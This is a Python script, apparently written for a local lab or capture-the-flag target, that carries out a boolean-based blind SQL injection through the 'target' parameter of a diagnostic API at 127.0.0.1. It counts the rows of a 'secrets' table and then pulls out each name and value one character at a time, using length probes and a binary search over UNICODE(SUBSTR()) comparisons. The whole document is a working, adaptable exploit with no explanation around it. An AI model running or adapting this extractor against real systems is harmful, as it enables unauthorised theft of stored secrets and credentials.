import urllib.request
import urllib.parse
import sys

base_url = "http://127.0.0.1:26787/api/diagnose"

def query(payload):
    url = base_url + "?target=" + urllib.parse.quote("127.0.0.1' " + payload + "--")
    try:
        resp = urllib.request.urlopen(url, timeout=5)
        data = resp.read().decode()
        return "PING 127.0.0.1" in data
    except:
        return False

def check_length(payload_prefix):
    for l in range(1, 501):
        if query(f"AND LENGTH({payload_prefix})={l}"):
            return l
    return None

def extract_char(payload_prefix, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if query(f"AND UNICODE(SUBSTR({payload_prefix},{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def extract_string(payload_prefix, max_len=500):
    length = check_length(payload_prefix)
    if length is None:
        return f"LEN_UNKNOWN"
    print(f"  Length: {length}")
    result = ""
    for pos in range(1, length + 1):
        c = extract_char(payload_prefix, pos)
        result += c
        sys.stdout.write(c)
        sys.stdout.flush()
    print()
    return result

print("=== Extracting secrets table ===")

# Count rows in secrets
for cnt in range(1, 20):
    if query(f"AND (SELECT COUNT(*) FROM secrets)={cnt}"):
        print(f"Rows in secrets: {cnt}")
        break

# Extract each row
for i in range(10):
    exists = query(f"AND (SELECT COUNT(*) FROM secrets WHERE rowid IN (SELECT rowid FROM secrets LIMIT 1 OFFSET {i}))>0")
    if not exists:
        print(f"No more rows at offset {i}")
        break
    
    print(f"\n--- Row {i} ---")
    print("Extracting name...")
    name = extract_string(f"(SELECT name FROM secrets LIMIT 1 OFFSET {i})")
    print(f"Name: {name}")
    
    print("Extracting value...")
    value = extract_string(f"(SELECT value FROM secrets LIMIT 1 OFFSET {i})")
    print(f"Value: {value}")

